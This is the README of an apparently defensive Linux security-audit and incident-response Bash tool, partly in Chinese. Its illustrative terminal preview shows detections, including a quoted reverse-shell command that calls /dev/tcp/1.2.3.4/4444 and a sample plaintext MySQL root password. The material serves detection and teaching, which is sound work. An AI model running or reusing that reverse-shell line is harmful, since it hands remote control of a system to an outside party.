# 🛡️ LynaGuard: Advanced Linux Security Audit & Incident Response Tool

[![License](https://img.shields.io/badge/license-MIT-blue.svg)](LICENSE)
[![Platform](https://img.shields.io/badge/platform-Linux-lightgrey.svg)](#)
[![Bash](https://img.shields.io/badge/shell-Bash%20%3E%3D%204.0-orange.svg)](#)

> ⚡ **A lightweight, zero-dependency, hyper-fast security audit tool designed for Linux incident response and threat hunting.** 

LynaGuard 是一个专为系统管理员与安全工程师设计的 **Linux 风险自查与应急响应脚本**。无需安装任何第三方依赖，一键自动化复盘系统痕迹，精准捕获潜伏在历史命令、凭据配置、反弹 Shell、恶意进程以及隐藏挖矿木马中的高危风险。

---

## 📸 Terminal Preview (演示图视觉构想)

```text
    __                      ______                      __
   / /_  ______  ____ _    / ____/_  ______ ___________/ /
  / / / / / __ \/ __ `/   / / __/ / / / __ `/ ___/ __  / 
 / / /_/ / / / / /_/ /   / /_/ / /_/ / /_/ / /  / /_/ /  
/_/\__, /_/ /_/\__,_/    \____/\__,_/\__,_/_/   \__,_/   
  /____/                                                 

[+] [2026-05-19 14:19:23] Initialization completed. Running as root...
--------------------------------------------------------------------------------
[🔥] STEP 1: Analyzing Bash Histories & Leakage...
    [!] CRITICAL: Found plaintext password in /root/.bash_history (Line 42: "mysql -uroot -pP@ssw0rd")
    [!] WARNING: History file size abnormally large or recently cleared.

[💀] STEP 2: Hunting Backdoors & Reverse Shells...
    [🚨] ALERT: Active reverse shell detected! 
        -> PID: 18293 | bash -i >& /dev/tcp/1.2.3.4/4444 0>&1
    [!] WARNING: Unauthorized SSH Authorized_key found for user 'nobody'.

[⛏️] STEP 3: Detecting Malicious & Crypto-Mining Activity...
    [🚨] ALERT: High CPU anomaly detected. 
        -> Process: [kworker/u:3] (PID: 9942) utilizing 98.4% CPU.
    [!] CRITICAL: Found stratum mining protocol string in process memory.

[🔒] STEP 4: Evaluating Account & Password Security...
    [!] WARNING: User 'testuser' has an empty or null password field in /etc/shadow.
--------------------------------------------------------------------------------
[📊] AUDIT SUMMARY:
    ● Critical Risks: 3 | ● Warnings: 4 | ● System Status: COMPROMISED ❌